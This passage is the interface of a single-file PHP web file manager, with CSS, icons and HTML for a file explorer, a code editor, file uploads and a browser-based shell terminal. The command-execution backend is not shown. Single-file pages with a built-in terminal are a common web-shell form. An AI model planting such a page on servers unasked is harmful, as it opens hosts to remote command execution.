        'sun' => '<circle cx="12" cy="12" r="4"/><path d="M12 2v2m0 16v2M4.9 4.9l1.4 1.4m11.4 11.4 1.4 1.4M2 12h2m16 0h2M4.9 19.1l1.4-1.4m11.4-11.4 1.4-1.4"/>',
        'moon' => '<path d="M21 12.8A9 9 0 1 1 11.2 3a7 7 0 0 0 9.8 9.8z"/>',
        'save' => '<path d="M19 21H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h11l5 5v11a2 2 0 0 1-2 2z"/><path d="M17 21v-8H7v8M7 3v5h8"/>',
        'fileplus' => '<path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><path d="M14 2v6h6M12 12v6M9 15h6"/>',
        'folderplus' => '<path d="M3 7a2 2 0 0 1 2-2h5l2 2h7a2 2 0 0 1 2 2v9a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z"/><path d="M12 11v6M9 14h6"/>',
        'check' => '<path d="m5 13 4 4L19 7"/>',
        'wrap' => '<path d="M3 6h18M3 12h13a3 3 0 0 1 0 6h-3m0 0 2-2m-2 2 2 2M3 18h6"/>',
        'find' => '<circle cx="11" cy="11" r="7"/><path d="m16 16 4 4M8 11h6"/>',
        'terminal' => '<rect x="3" y="4" width="18" height="16" rx="2"/><path d="m7 9 3 3-3 3M13 15h4"/>',
    );

    return '<svg width="'.$size.'" height="'.$size.'" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round">'.(isset($icons[$name]) ? $icons[$name] : '').'</svg>';
}

function sizeFormat($bytes) {
    if ($bytes >= 1073741824) return round($bytes / 1073741824, 2) . ' GB';
    if ($bytes >= 1048576) return round($bytes / 1048576, 2) . ' MB';
    if ($bytes >= 1024) return round($bytes / 1024, 2) . ' KB';
    return $bytes . ' B';
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>File Manager</title>
<style>
:root {
    color-scheme:dark;
    --bg:#0b0d12;
    --sidebar:#10131a;
    --panel:#131720;
    --panel2:#181d28;
    --border:#242a37;
    --text:#e5e9f2;
    --muted:#858fa3;
    --blue:#6595ff;
    --blue-bg:#172744;
    --hover:#191f2b;
    --input:#0e1118;
    --modal:#171c27;
    --th:#768195;
    --row-border:#202632;
    --code-bg:#10141c;
    --code-gutter:#0c1017;
    --code-text:#d6e0f0;
    --shadow:#0008;
}

body.light {
    color-scheme:light;
    --bg:#f3f6fc;
    --sidebar:#ffffff;
    --panel:#ffffff;
    --panel2:#f2f5fb;
    --border:#e3e8f1;
    --text:#17202f;
    --muted:#6b7689;
    --blue:#2f6bff;
    --blue-bg:#e9f0ff;
    --hover:#f1f5fd;
    --input:#ffffff;
    --modal:#ffffff;
    --th:#7b8698;
    --row-border:#eef2f8;
    --code-bg:#ffffff;
    --code-gutter:#f5f7fc;
    --code-text:#1c2537;
    --shadow:#0b1b3a14;
}

* {box-sizing:border-box}
[hidden] {display:none !important}

body {
    margin:0;
    background:var(--bg);
    color:var(--text);
    font:14px Inter,-apple-system,BlinkMacSystemFont,"Segoe UI",sans-serif;
    transition:background .2s,color .2s;
}

button,input,textarea,select {font:inherit}
button {cursor:pointer}
a {color:inherit;text-decoration:none}

.app {display:flex;min-height:100vh}

.sidebar {
    width:240px;
    background:var(--sidebar);
    border-right:1px solid var(--border);
    padding:25px 17px;
    display:flex;
    flex-direction:column;
    flex-shrink:0;
}

.logo {
    display:flex;
    align-items:center;
    gap:11px;
    font-size:17px;
    font-weight:700;
    padding:0 9px 28px;
}

.logo-icon {
    background:var(--blue-bg);
    color:var(--blue);
    width:36px;height:36px;
    display:grid;place-items:center;
    border-radius:10px;
}

.nav-label {
    color:var(--muted);
    font-size:10px;
    font-weight:700;
    letter-spacing:1.3px;
    padding:0 10px;
    margin:12px 0 9px;
    opacity:.8;
}

.nav-item {
    display:flex;
    align-items:center;
    gap:12px;
    padding:10px 12px;
    border:0;
    background:transparent;
    width:100%;
    text-align:left;
    border-radius:8px;
    color:var(--muted);
    margin-bottom:4px;
    font-size:13px;
    transition:.15s;
}

.nav-item:hover,.nav-item.active {
    background:var(--blue-bg);
    color:var(--blue);
}

.sidebar-bottom {
    margin-top:auto;
    border-top:1px solid var(--border);
    padding:18px 10px 0;
    color:var(--muted);
    font-size:11px;
    line-height:1.8;
}

.main {flex:1;min-width:0}

.topbar {
    height:72px;
    border-bottom:1px solid var(--border);
    display:flex;
    align-items:center;
    justify-content:space-between;
    gap:12px;
    padding:0 35px;
    position:sticky;
    top:0;
    background:var(--bg);
    z-index:12;
}

.top-title {font-size:15px;font-weight:600}

.top-right {
    display:flex;
    align-items:center;
    gap:8px;
    color:var(--muted);
    font-size:12px;
}

.status {
    width:7px;height:7px;
    display:inline-block;
    border-radius:50%;
    background:#4ade80;
    margin-right:5px;
}

.content {
    max-width:1250px;
    margin:auto;
    padding:34px;
}

.welcome {
    display:flex;
    justify-content:space-between;
    align-items:center;
    gap:20px;
    margin-bottom:26px;
}

h1 {font-size:24px;margin:0 0 7px;letter-spacing:-.6px}
.subtitle {color:var(--muted);font-size:13px}

.actions {display:flex;gap:9px;flex-wrap:wrap}

.btn {
    display:inline-flex;
    align-items:center;
    justify-content:center;
    gap:8px;
    padding:10px 15px;
    border:1px solid var(--border);
    border-radius:8px;
    background:var(--panel2);
    color:var(--text);
    font-size:12px;
    font-weight:600;
    transition:.15s;
}

.btn:hover {background:var(--hover)}
.btn:disabled {opacity:.45;cursor:not-allowed}
.btn.primary {background:#467af0;border-color:#467af0;color:white}
.btn.primary:hover {background:#5688ff}
.btn.danger {color:#ff737d}
.btn.sm {padding:7px 11px;font-size:11px}

.stats {
    display:grid;
    grid-template-columns:repeat(4,1fr);
    gap:15px;
    margin-bottom:25px;
}

.stat {
    background:var(--panel);
    border:1px solid var(--border);
    border-radius:11px;
    padding:17px;
    min-width:0;
}

.stat-label {color:var(--muted);font-size:11px}
.stat-value {font-size:22px;font-weight:700;margin-top:8px;overflow-wrap:anywhere}

.panel {
    background:var(--panel);
    border:1px solid var(--border);
    border-radius:11px;
    overflow:hidden;
}

.panel-header {
    padding:16px 20px;
    display:flex;
    justify-content:space-between;
    align-items:flex-start;
    gap:14px;
    border-bottom:1px solid var(--border);
    background:var(--panel);
}

.panel-title {font-weight:650;font-size:13px}

.breadcrumb {
    display:flex;
    align-items:center;
    gap:8px;
    flex-wrap:wrap;
    color:var(--muted);
    font-size:12px;
}

.breadcrumb a:hover {color:var(--blue)}
.breadcrumb span {color:var(--muted);opacity:.5}

.header-tools {display:flex;align-items:center;gap:8px;flex-shrink:0}

.search {
    width:220px;
    background:var(--input);
    border:1px solid var(--border);
    padding:9px 12px;
    border-radius:7px;
    color:var(--text);
    outline:none;
}

.search:focus {border-color:var(--blue)}

table {width:100%;border-collapse:collapse}
th {
    color:var(--th);
    font-size:10px;
    letter-spacing:.8px;
    text-align:left;
    font-weight:700;
    padding:13px 20px;
    border-bottom:1px solid var(--border);
    white-space:nowrap;
}

th.sortable {cursor:pointer;user-select:none}
th.sortable:hover {color:var(--text)}
.sort-ind {opacity:.45;font-size:9px}

td {
    padding:11px 20px;
    border-bottom:1px solid var(--row-border);
    font-size:12px;
    vertical-align:middle;
}

tr:last-child td {border-bottom:0}
tbody tr:hover {background:var(--hover)}

.cell-check {width:34px;padding-right:0}
.pick {width:15px;height:15px;accent-color:#467af0;cursor:pointer}

.file-name {
    display:flex;
    align-items:center;
    gap:12px;
    font-weight:550;
    min-width:180px;
    overflow-wrap:anywhere;
}

.file-icon {
    width:35px;height:35px;
    display:grid;place-items:center;
    border-radius:8px;
    background:#20283a;
    color:#8aaeff;
    flex-shrink:0;
}

.file-icon.folder {background:#2a261c;color:#e9bd67}
.file-icon.php,.file-icon.purple {background:#28223c;color:#b59aff}
.file-icon.green {background:#1c3028;color:#65d9a0}
.file-icon.orange {background:#33261e;color:#ffae72}
.file-icon.yellow {background:#33301d;color:#e9d36b}
.file-icon.red {background:#382127;color:#ff8290}
.file-icon.gray {background:#252b35;color:#aab3c3}
.file-icon.blue {background:#1e2c42;color:#83b2ff}

body.light .file-icon {background:#e9eef8;color:#3f6bd8}
body.light .file-icon.folder {background:#fff5d9;color:#c08a12}
body.light .file-icon.php,body.light .file-icon.purple {background:#efe8ff;color:#7b4dd6}
body.light .file-icon.green {background:#e2f7ec;color:#17945f}
body.light .file-icon.orange {background:#fff0e2;color:#c97126}
body.light .file-icon.yellow {background:#fdf8dd;color:#a8891b}
body.light .file-icon.red {background:#ffe9ec;color:#d83c4d}
body.light .file-icon.gray {background:#eef1f7;color:#66728a}
body.light .file-icon.blue {background:#e4efff;color:#2f6bff}

.muted {color:var(--muted)}
.nowrap {white-space:nowrap}

.row-actions {
    display:flex;
    justify-content:flex-end;
    gap:3px;
    align-items:center;
}

.row-actions form {display:inline-flex;margin:0}

.icon-btn {
    width:32px;height:32px;
    display:inline-grid;place-items:center;
    border:1px solid transparent;
    background:transparent;
    color:var(--muted);
    border-radius:7px;
    flex-shrink:0;
}

.icon-btn:hover {background:var(--blue-bg);color:var(--blue)}
.icon-btn.delete:hover {color:#ff737d;background:#382127}
body.light .icon-btn.delete:hover {background:#ffe9ec;color:#d83c4d}

.empty {
    text-align:center;
    padding:65px 20px;
    color:var(--muted);
}

.empty-icon {margin-bottom:14px;color:var(--muted);opacity:.6}
.empty strong {display:block;color:var(--text);margin-bottom:7px}

.no-results {display:none;text-align:center;padding:38px;color:var(--muted);font-size:12px}
/* editor */
.editor {
    background:var(--code-bg);
    border:1px solid var(--border);
    border-radius:10px;
    overflow:hidden;
}

.editor-header {
    padding:13px 18px;
    border-bottom:1px solid var(--border);
    display:flex;
    justify-content:space-between;
    align-items:center;
    gap:12px;
    flex-wrap:wrap;
    background:var(--panel);
}

.editor-header .file-name {min-width:0;font-size:13px}
.editor-header .file-icon {width:31px;height:31px}

.dirty-dot {
    width:7px;height:7px;
    border-radius:50%;
    background:#ffb454;
    display:none;
    margin-left:2px;
}

.dirty .dirty-dot {display:inline-block}

.find-panel {
    display:none;
    gap:8px;
    align-items:center;
    flex-wrap:wrap;
    padding:10px 14px;
    border-bottom:1px solid var(--border);
    background:var(--panel2);
}

.find-panel.show {display:flex}
.find-panel .field {margin:0;padding:8px 10px;font-size:12px;width:190px}
.find-panel .btn {padding:8px 11px}

.editor-body {
    display:flex;
    height:calc(100vh - 300px);
    min-height:320px;
    overflow:hidden;
    position:relative;
}

.gutter {
    width:54px;
    flex-shrink:0;
    overflow:hidden;
    background:var(--code-gutter);
    border-right:1px solid var(--border);
    padding:14px 9px 14px 0;
    text-align:right;
    color:var(--muted);
    opacity:.7;
    font:13px/1.65 "SFMono-Regular",Consolas,"Liberation Mono",monospace;
    user-select:none;
    white-space:pre;
}

.gutter-inner {will-change:transform}

.code-layer {position:relative;flex:1;min-width:0;overflow:hidden}

.hl,#code {
    position:absolute;
    inset:0;
    margin:0;
    padding:14px 18px;
    border:0;
    font:13px/1.65 "SFMono-Regular",Consolas,"Liberation Mono",monospace;
    tab-size:4;
    white-space:pre;
    overflow:auto;
}

.hl {
    pointer-events:none;
    overflow:hidden;
    color:var(--code-text);
    background:transparent;
}

.hl code {font:inherit;display:block}

#code {
    width:100%;
    resize:none;
    background:transparent;
    color:var(--code-text);
    outline:none;
    caret-color:var(--text);
}

.editor-body.hl-on #code {color:transparent}
.editor-body.hl-on .hl {display:block}

#code::selection {background:#3f5f9e66}
body.light #code::selection {background:#b9ccff}

.wrap .hl,.wrap #code {white-space:pre-wrap;overflow-wrap:anywhere}

.tok-comment {color:#6b7a90;font-style:italic}
.tok-string {color:#7fd6a2}
.tok-kw {color:#c792ea}
.tok-var {color:#ffb86c}
.tok-num {color:#f78fb3}
.tok-fn {color:#82aaff}
.tok-tag {color:#ff9e64}

body.light .tok-comment {color:#94a0b4}
body.light .tok-string {color:#1f8a54}
body.light .tok-kw {color:#8b3ec4}
body.light .tok-var {color:#b2660a}
body.light .tok-num {color:#c2185b}
body.light .tok-fn {color:#1a56db}
body.light .tok-tag {color:#c2410c}

.editor-footer {
    padding:11px 18px;
    background:var(--panel);
    border-top:1px solid var(--border);
    display:flex;
    justify-content:space-between;
    align-items:center;
    gap:10px;
    flex-wrap:wrap;
    font-size:11px;
    color:var(--muted);
}

kbd {
    background:var(--panel2);
    border:1px solid var(--border);
    border-bottom-width:2px;
    padding:1px 5px;
    border-radius:4px;
    font-size:10px;
    font-family:inherit;
}

/* terminal */
.term-health {
    display:flex;
    align-items:center;
    gap:9px;
    padding:10px 14px;
    margin-bottom:10px;
    border:1px solid var(--border);
    border-radius:9px;
    background:var(--panel);
    color:var(--muted);
    font-size:12px;
    font-weight:700;
    letter-spacing:.4px;
    cursor:pointer;
    user-select:none;
    transition:.15s;
}

.term-health-dot {
    width:8px;height:8px;
    border-radius:50%;
    background:currentColor;
    flex-shrink:0;
}

.term-health.checking {color:var(--muted)}
.term-health.checking .term-health-dot {animation:termPulse 1s infinite}

.term-health.ok {
    color:#4ade80;
    border-color:#1f5138;
    background:#0e2019;
}

.term-health.ok .term-health-dot {box-shadow:0 0 9px #4ade8099}

.term-health.error {
    color:#ff8b97;
    border-color:#5a2730;
    background:#201114;
}

body.light .term-health.ok {background:#eafbf1;border-color:#b7e8cc;color:#15803d}
body.light .term-health.error {background:#fff0f1;border-color:#ffd0d5;color:#c81e2d}

@keyframes termPulse {50% {opacity:.2}}

.term-tabs {
    display:flex;
    gap:6px;
    align-items:center;
    margin-bottom:10px;
    overflow-x:auto;
    padding-bottom:2px;
}

.term-tab {
    display:inline-flex;
    align-items:center;
    gap:8px;
    padding:8px 13px;
    border:1px solid var(--border);
    background:var(--panel);
    color:var(--muted);
    border-radius:8px;
    font-size:12px;
    font-weight:600;
    white-space:nowrap;
}

.term-tab:hover {color:var(--text)}
.term-tab.active {background:#0d121b;border-color:#1b2330;color:#e8eef8}
body.light .term-tab.active {background:#1a2232;color:#fff;border-color:#1a2232}

.term-tab .term-close {
    font-size:15px;
    line-height:1;
    opacity:.45;
    border-radius:4px;
    padding:0 1px;
}

.term-tab .term-close:hover {opacity:1;color:#ff8b97}
.term-add {border-style:dashed;font-size:15px;line-height:1;padding:6px 12px;color:var(--muted)}

.term-card {
    background:#0a0e14;
    border:1px solid var(--border);
    border-radius:11px;
    overflow:hidden;
    box-shadow:0 20px 60px var(--shadow);
}

.term-head {
    display:flex;
    align-items:center;
    gap:10px;
    padding:10px 15px;
    background:#0d121b;
    border-bottom:1px solid #1b2330;
    color:#7d8ea6;
    font-size:11px;
}

.term-dots {display:flex;gap:6px;flex-shrink:0}
.term-dots span {width:10px;height:10px;border-radius:50%;background:#2c3648}
.term-dots span:nth-child(1){background:#ff5f57}
.term-dots span:nth-child(2){background:#febc2e}
.term-dots span:nth-child(3){background:#28c840}

.term-title {
    flex:1;
    text-align:center;
    font-family:"SFMono-Regular",Consolas,monospace;
    white-space:nowrap;
    overflow:hidden;
    text-overflow:ellipsis;
}

.term-status {font-size:10px;text-transform:uppercase;letter-spacing:.7px;color:#5b6b82;flex-shrink:0}
.term-status.busy {color:#ffb454}

.term-screen {
    height:calc(100vh - 300px);
    min-height:300px;
    overflow:auto;
    padding:16px 18px;
    background:#0a0e14;
    color:#c3cede;
    font:12.5px/1.65 "SFMono-Regular",Consolas,"Liberation Mono",monospace;
    cursor:text;
}

.term-banner {
    color:#7d8ea6;
    border-bottom:1px dashed #1f2a3a;
    padding-bottom:12px;
    margin-bottom:12px;
    white-space:pre-wrap;
}

.term-line {white-space:pre-wrap;overflow-wrap:anywhere;margin:0 0 2px}
.term-cmd {color:#e8eef8}
.term-cmd .term-user {color:#4ade80}
.term-out {color:#b9c6d6;margin-bottom:9px}
.term-err {color:#ff8b97;margin-bottom:9px}
.term-meta {color:#5b6b82}

.term-inputline {
    display:flex;
    align-items:center;
    gap:9px;
    padding:11px 15px;
    background:#0d121b;
    border-top:1px solid #1b2330;
}

.term-prompt {
    color:#4ade80;
    font:12.5px/1.5 "SFMono-Regular",Consolas,monospace;
    white-space:nowrap;
    overflow:hidden;
    text-overflow:ellipsis;
    max-width:46%;
    flex-shrink:0;
}

.term-input {
    flex:1;
    min-width:0;
    background:transparent;
    border:0;
    outline:none;
    color:#e8eef8;
    font:12.5px/1.5 "SFMono-Regular",Consolas,monospace;
    padding:2px 0;
}

.term-input:disabled {opacity:.5}
.term-input::placeholder {color:#3f4c60}

/* upload */
.dropzone {
    border:1px dashed var(--border);
    border-radius:10px;
    padding:24px;
    text-align:center;
    background:var(--panel2);
    margin:20px;
    cursor:pointer;
    transition:.2s;
}

.dropzone:hover,.dropzone.drag {border-color:var(--blue);background:var(--blue-bg)}
.dropzone p {color:var(--muted);font-size:12px;margin:6px 0 0}
.dropzone strong {font-size:13px}

.progress {
    height:6px;
    border-radius:99px;
    background:var(--border);
    overflow:hidden;
    margin:14px auto 0;
    max-width:420px;
    display:none;
}

.progress.show {display:block}
.progress-bar {
    height:100%;
    width:0;
    background:#467af0;
    border-radius:99px;
    transition:width .15s;
}

.drag-overlay {
    position:fixed;
    inset:0;
    background:#0b0d12cc;
    backdrop-filter:blur(2px);
    border:3px dashed var(--blue);
    z-index:60;
    display:none;
    place-items:center;
    color:var(--blue);
    font-size:16px;
    font-weight:600;
    pointer-events:none;
}

.drag-overlay.show {display:grid}

/* modal */
.modal {
    position:fixed;
    inset:0;
    background:#000a;
    display:none;
    align-items:center;
    justify-content:center;
    z-index:40;
    padding:15px;
}

.modal.show {display:flex}

.modal-box {
    width:100%;
    max-width:400px;
    background:var(--modal);
    border:1px solid var(--border);
    border-radius:12px;
    padding:23px;
    box-shadow:0 20px 80px var(--shadow);
    max-height:92vh;
    overflow:auto;
}

.modal-box.wide {max-width:860px}

.modal-box h3 {margin:0 0 18px;font-size:16px}

.field {
    width:100%;
    background:var(--input);
    border:1px solid var(--border);
    padding:11px 12px;
    border-radius:7px;
    color:var(--text);
    outline:none;
    margin-bottom:14px;
}

.field:focus {border-color:var(--blue)}

.hint {font-size:11px;color:var(--muted);margin:-8px 0 14px}

.modal-actions {
    display:flex;
    justify-content:flex-end;
    gap:8px;
    flex-wrap:wrap;
}

/* preview */
.preview-body {
    background:var(--panel2);
    border:1px solid var(--border);
    border-radius:9px;
    min-height:220px;
    max-height:62vh;
    display:grid;
    place-items:center;
    overflow:auto;
    margin-bottom:14px;
}

.preview-body img,.preview-body video {max-width:100%;max-height:62vh;display:block;border-radius:6px}
.preview-body audio {width:min(100%,460px);margin:20px}
.preview-body iframe {width:100%;height:62vh;border:0;border-radius:6px;background:#fff}
.preview-body pre {margin:0;padding:16px;width:100%;align-self:start;font:12px/1.6 "SFMono-Regular",Consolas,monospace;white-space:pre-wrap;overflow-wrap:anywhere}
.preview-body .muted {padding:20px;text-align:center}

/* toast */
.toasts {
    position:fixed;
    bottom:24px;
    right:24px;
    z-index:70;
    display:flex;
    flex-direction:column;
    gap:8px;
    align-items:flex-end;
}

.toast {
    background:var(--modal);
    border:1px solid var(--border);
    border-left:3px solid #4ade80;
    padding:11px 16px;
    border-radius:8px;
    color:var(--text);
    font-size:12px;
    box-shadow:0 10px 30px var(--shadow);
    animation:toastIn .2s ease-out;
    max-width:320px;
}

.toast.error {border-left-color:#ff737d}
.toast.info {border-left-color:#6595ff}

@keyframes toastIn {
    from {opacity:0;transform:translateY(8px)}
    to {opacity:1;transform:none}
}

/* bulk bar */
.bulkbar {
    position:fixed;
    bottom:22px;
    left:50%;
    transform:translateX(-50%) translateY(90px);
    background:var(--modal);
    border:1px solid var(--border);
    border-radius:12px;
    padding:9px 12px;
    display:flex;
    align-items:center;
    gap:7px;
    box-shadow:0 16px 50px var(--shadow);
    z-index:35;
    transition:transform .22s;
    flex-wrap:wrap;
    justify-content:center;
    max-width:calc(100vw - 24px);
}

.bulkbar.show {transform:translateX(-50%)}
.bulkbar b {font-size:12px;padding:0 6px;white-space:nowrap}
.bulkbar .btn {padding:8px 10px;font-size:11px}

/* grid view */
.grid-view table,
.grid-view tbody {display:block}

.grid-view thead {display:none}

.grid-view tbody {
    display:grid;
    grid-template-columns:repeat(auto-fill,minmax(158px,1fr));
    gap:12px;
    padding:16px;
}

.grid-view tbody tr {
    display:flex;
    flex-direction:column;
    gap:8px;
    border:1px solid var(--border);
    border-radius:10px;
    padding:13px;
    background:var(--panel2);
    position:relative;
    min-height:128px;
}

.grid-view tbody tr:hover {background:var(--hover)}
.grid-view td {display:none;padding:0;border:0}
.grid-view td.cell-name {display:block}
.grid-view .cell-check {display:block;position:absolute;top:10px;right:10px;width:auto}
.grid-view .file-name {flex-direction:column;align-items:flex-start;gap:9px;min-width:0;font-size:12px;word-break:break-word;padding-right:20px}
.grid-view .row-actions {display:none;position:absolute;bottom:9px;right:9px;background:var(--panel2);border-radius:7px;padding:1px}
.grid-view tbody tr:hover .row-actions {display:flex}

.grid-view tr.row-back,
.grid-view tr.row-empty {grid-column:1/-1;min-height:auto;background:transparent;border-style:dashed}
.grid-view tr.row-back td,
.grid-view tr.row-empty td {display:block}
.grid-view tr.row-back .file-name {flex-direction:row;align-items:center}

@media(hover:none) {
    .grid-view .row-actions {display:flex}
}

@media(max-width:1000px) {
    .stats {grid-template-columns:repeat(2,1fr)}
}

@media(max-width:850px) {
    .sidebar {width:65px;padding:20px 10px}
    .logo {padding:0 4px 26px}
    .logo-text,.nav-label,.nav-item span,.sidebar-bottom {display:none}
    .nav-item {justify-content:center;padding:12px}
    .content {padding:22px}
    .topbar {padding:0 22px}
}

@media(max-width:600px) {
    .content {padding:17px 12px}
    .topbar {height:60px;padding:0 14px}
    .top-right .php-ver {display:none}
    .welcome {align-items:flex-start;flex-direction:column}
    .stats {gap:8px;grid-template-columns:repeat(2,1fr)}
    .stat {padding:12px}
    .stat-value {font-size:17px}
    .stat-label {font-size:10px}
    .panel-header {align-items:flex-start;flex-direction:column}
    .header-tools {width:100%}
    .search {width:100%;flex:1}
    th,td {padding:10px 9px}
    .hide-mobile {display:none}
    .file-name {min-width:0}
    .file-icon {width:31px;height:31px}
    .actions {width:100%}
    .actions .btn {flex:1}
    .editor-body {height:calc(100vh - 330px)}
    .gutter {width:42px;padding-right:7px}
    .find-panel .field {width:100%}
    .term-screen {height:calc(100vh - 350px)}
    .term-prompt {max-width:38%}
}
</style>
</head>
<body>

<div class="app">

<aside class="sidebar">
    <div class="logo">
        <div class="logo-icon"><?php echo icon('code',21) ?></div>
        <span class="logo-text">File Manager</span>
    </div>

    <div class="nav-label">WORKSPACE</div>

    <a class="nav-item <?php echo (!$isEditing && !$isTerm) ? 'active' : '' ?>" href="?">
        <?php echo icon('home') ?> <span>File Explorer</span>
    </a>

    <a class="nav-item" href="?dir=<?php echo urlencode($dir) ?>">
        <?php echo icon('folder') ?> <span>Current Folder</span>
    </a>

    <a class="nav-item <?php echo $isTerm ? 'active' : '' ?>" href="?dir=<?php echo urlencode($dir) ?>&term=1">
        <?php echo icon('terminal') ?> <span>Terminal</span>
    </a>

    <div class="nav-label">TOOLS</div>

    <button class="nav-item" type="button" onclick="document.getElementById('fileInput').click()">
        <?php echo icon('upload') ?> <span>Upload Files</span>
    </button>

    <button class="nav-item" type="button" onclick="openModal('fileModal')">
        <?php echo icon('fileplus') ?> <span>New File</span>
    </button>

    <button class="nav-item" type="button" onclick="openModal('folderModal')">
        <?php echo icon('folderplus') ?> <span>New Folder</span>
    </button>

    <div class="sidebar-bottom">
        <div>PHP File Manager</div>
        <div>Single file &middot; terminal</div>
    </div>
</aside>

<div class="main">

<header class="topbar">
    <div class="top-title">Workspace / <?php echo $isEditing ? 'Editor' : ($isTerm ? 'Terminal' : 'Files') ?></div>
    <div class="top-right">
        <span><i class="status"></i> Ready</span>
        <span class="php-ver">PHP <?php echo fm_php_ver() ?></span>
        <button class="icon-btn" type="button" id="themeBtn" onclick="toggleTheme()" title="Toggle theme"><?php echo icon('moon',17) ?></button>
        <button class="icon-btn" type="button" id="viewBtn" onclick="toggleView()" title="Grid / list view" <?php echo ($isEditing || $isTerm) ? 'hidden' : '' ?>><?php echo icon('grid',17) ?></button>
    </div>
</header>

<div class="content">

<?php if ($isEditing): ?>

<?php
    $editName = basename($editing);
    $editExt  = strtolower(pathinfo($editName, PATHINFO_EXTENSION));
    $editSize = (int)@filesize($editing);
    $editLang = $editExt === 'phtml' ? 'php' : $editExt;
?>

<div class="welcome">
    <div>
        <h1>Code Editor</h1>
        <div class="subtitle">Editing <?php echo fm_h($editName) ?></div>
    </div>
    <div class="actions">
        <a href="?dir=<?php echo urlencode($dir) ?>" class="btn"><?php echo icon('back') ?> Back to files</a>
        <a class="btn" href="?dir=<?php echo urlencode($dir) ?>&download=<?php echo urlencode($editName) ?>"><?php echo icon('download') ?> Download</a>
    </div>
</div>

<form method="post" class="editor" id="editForm">
    <div class="editor-header" id="editorHead">
        <div class="file-name">
            <div class="file-icon blue"><?php echo icon('code') ?></div>
            <?php echo fm_h($editName) ?>
            <span class="dirty-dot" title="Unsaved changes"></span>
        </div>
        <div class="header-tools">
            <span class="muted"><?php echo $editExt !== '' ? strtoupper($editExt) : 'TEXT' ?></span>
            <button class="icon-btn" type="button" onclick="toggleWrap()" title="Word wrap"><?php echo icon('wrap',16) ?></button>
            <button class="icon-btn" type="button" onclick="toggleFind(true)" title="Find &amp; replace"><?php echo icon('find',16) ?></button>
            <button class="btn primary" name="save" type="submit"><?php echo icon('save',15) ?> Save</button>
        </div>
    </div>

    <div class="find-panel" id="findPanel">
        <input class="field" id="findInput" placeholder="Find..." autocomplete="off">
        <input class="field" id="replaceInput" placeholder="Replace with..." autocomplete="off">
        <button class="btn" type="button" onclick="findNext()">Next</button>
        <button class="btn" type="button" onclick="replaceOne()">Replace</button>
        <button class="btn" type="button" onclick="replaceAll()">Replace all</button>
        <span class="muted" id="findCount"></span>
        <button class="icon-btn" type="button" onclick="toggleFind(false)" title="Close"><?php echo icon('close',15) ?></button>
    </div>

    <input type="hidden" name="file" value="<?php echo fm_h($editName) ?>">
    <input type="hidden" name="dir" value="<?php echo fm_h($dir) ?>">

    <div class="editor-body" id="editorBody">
        <div class="gutter"><div class="gutter-inner" id="gutterInner"></div></div>
        <div class="code-layer">
            <pre class="hl" id="hl" aria-hidden="true"><code></code></pre>
            <textarea id="code" name="content" spellcheck="false" data-lang="<?php echo fm_h($editLang) ?>" data-name="<?php echo fm_h($editName) ?>"><?php echo fm_h((string)@file_get_contents($editing)) ?></textarea>
        </div>
    </div>

    <div class="editor-footer">
        <span><span id="cursorPos">Ln 1, Col 1</span> &middot; <?php echo sizeFormat($editSize) ?></span>
        <span><kbd>Ctrl</kbd>+<kbd>S</kbd> save &middot; <kbd>Ctrl</kbd>+<kbd>F</kbd> find &middot; <kbd>Tab</kbd> indent</span>
    </div>
</form>

<?php elseif ($isTerm): ?>

<div class="term-health checking" id="termHealth" onclick="termHealthCheck(true)" title="Klik untuk cek ulang">
    <span class="term-health-dot"></span>
    <span id="termHealthText">Memeriksa koneksi terminal...</span>
</div>

<div class="term-tabs" id="termTabs"></div>

<div class="term-card">
    <div class="term-head">
        <div class="term-dots"><span></span><span></span><span></span></div>
        <div class="term-title" id="termTitle"><?php echo fm_h($dir === '' ? '~' : '~/' . $dir) ?></div>
        <div class="term-status" id="termStatus">idle</div>
    </div>

    <div class="term-screen" id="termScreen">
        <div class="term-banner">Ketik perintah lalu tekan Enter
<span class="term-meta">&uarr;&darr; history &middot; Ctrl+L clear &middot; Ctrl+C stop &middot; cd folder untuk pindah &middot; + untuk terminal baru</span></div>
        <div id="termLog"></div>
    </div>

    <div class="term-inputline">
        <span class="term-prompt" id="termPrompt"><?php echo fm_h($dir === '' ? '~' : '~/' . $dir) ?> $</span>
        <input class="term-input" id="termInput" autocomplete="off" autocapitalize="off" spellcheck="false" placeholder="ls -la" autofocus>
        <button class="btn sm primary" type="button" id="termRun" onclick="termRun()">Run</button>
    </div>
</div>

<?php else: ?>

<div class="welcome">
    <div>
        <h1>File Explorer</h1>
        <div class="subtitle">Manage your files and directories in one place.</div>
    </div>

    <div class="actions">
        <button class="btn" type="button" onclick="openModal('fileModal')">
            <?php echo icon('fileplus') ?> New File
        </button>
        <button class="btn" type="button" onclick="openModal('folderModal')">
            <?php echo icon('folderplus') ?> New Folder
        </button>
        <button class="btn primary" type="button" onclick="document.getElementById('fileInput').click()">
            <?php echo icon('upload') ?> Upload Files
        </button>
    </div>
</div>

<div class="stats">
    <div class="stat">
        <div class="stat-label">Files</div>
        <div class="stat-value"><?php echo $totalFiles ?></div>
    </div>
    <div class="stat">
        <div class="stat-label">Folders</div>
        <div class="stat-value"><?php echo $totalFolders ?></div>
    </div>
    <div class="stat">
        <div class="stat-label">Total Size</div>
        <div class="stat-value"><?php echo sizeFormat($totalSize) ?></div>
    </div>
    <div class="stat">
        <div class="stat-label">Current Directory</div>
        <div class="stat-value" style="font-size:13px;font-weight:600">/<?php echo fm_h($dir) ?></div>
    </div>
</div>

<div class="panel" id="panel">

    <div class="panel-header">
        <div>
            <div class="panel-title">All Files</div>
            <div class="breadcrumb" style="margin-top:9px">
                <a href="?">Home</a>
                <?php foreach ($breadcrumbs as $crumb): ?>
                    <span>/</span>
                    <a href="?dir=<?php echo urlencode($crumb['path']) ?>"><?php echo fm_h($crumb['name']) ?></a>
                <?php endforeach; ?>
            </div>
        </div>

        <div class="header-tools">
            <input type="text" class="search" id="search" placeholder="Search files..." autocomplete="off">
            <button class="icon-btn" type="button" onclick="openModal('folderModal')" title="New folder"><?php echo icon('folderplus',17) ?></button>
        </div>
    </div>

    <form method="post" enctype="multipart/form-data" id="uploadForm">
